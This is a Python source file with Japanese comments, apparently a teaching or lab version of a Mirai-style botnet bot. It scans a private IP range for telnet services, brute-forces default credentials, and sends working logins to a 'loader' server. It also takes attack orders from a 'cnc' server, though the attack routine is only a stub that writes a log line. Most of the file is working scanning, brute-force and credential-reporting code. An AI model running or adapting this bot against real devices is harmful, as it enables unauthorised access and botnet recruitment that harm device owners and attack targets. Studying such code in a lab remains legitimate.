import ipaddress
import telnetlib
import threading
import socket
import datetime
import dataclasses
import time
import random

IP_RANGE = ipaddress.ip_network("172.20.20.0/28")
hosts = list(IP_RANGE.hosts())
random.shuffle(hosts)

TIMEOUT_SEC = 3

@dataclasses.dataclass
class Credential:
    username: str
    password: str

CREDENTIALS = (Credential("admin", "admin"), Credential("user", "pass"), Credential("root", ""))

"""
ip_address:port に対して攻撃を実行します。
"""
def execute_attack(ip_address, port):
    hostname = socket.gethostname()
    now = datetime.datetime.now().strftime("%H:%M:%S")

    with open("/root/attack_log", "w+") as f:
        f.write(f"[{hostname}] {now} Attack {ip_address}:{port}")

"""
cnc から送られる命令を実行します。
"""
def execute_operations_from_cnc():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect(("cnc", 2323))

    while True:
        raw_operation = s.recv(1024).decode()
        
        # コネクションの切断時
        if not raw_operation:
            break

        print("Recevied: ", raw_operation)

        ip_address, port = raw_operation.split(":")
        execute_attack(ip_address, port)
                
    print("Terminated connection to cnc")


"""
Telnet に対するログイン試行のロジックを実装します。
"""
class LoginAttemptor(telnetlib.Telnet):
    def attempt_to_login(self, credential: Credential) -> bool:
        self.read_until(b"login:", timeout=TIMEOUT_SEC) 
        self.write(f"{credential.username}\n".encode())

        self.read_until(b"Password: ", timeout=TIMEOUT_SEC)
        self.write(f"{credential.password}\n".encode())

        EXPECTED_RESPONSES = [b"Login incorrect", b"Welcome"]

        try:
            index, _, _ = self.expect(EXPECTED_RESPONSES)
        except TimeoutError:
            return False

        is_login_successful = EXPECTED_RESPONSES[index] == b"Welcome"
        return is_login_successful

"""
IP アドレスを選んでログイン試行し、成功したら loader に通知します。
"""
def scanner():
    loader_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    loader_socket.connect(("loader", 2323))

    for host in hosts:
        try:
            login_attemptor = LoginAttemptor(str(host), timeout=TIMEOUT_SEC)
        except (TimeoutError, ConnectionRefusedError):
            print(f"{host} doesn't open telnet service.")
            continue
        except:
            raise

        print(f"{host} established connection.")

        for credential in CREDENTIALS:
            is_login_successful = login_attemptor.attempt_to_login(credential)
            
            if is_login_successful:
                print("login succeeded:", host, credential)
                loader_socket.sendall(f"{host} {credential.username}:{credential.password}".encode())
                break
                
            time.sleep(1)

        login_attemptor.close()

if __name__ == "__main__":
    threading.Thread(target=scanner).start()
    threading.Thread(target=execute_operations_from_cnc).start()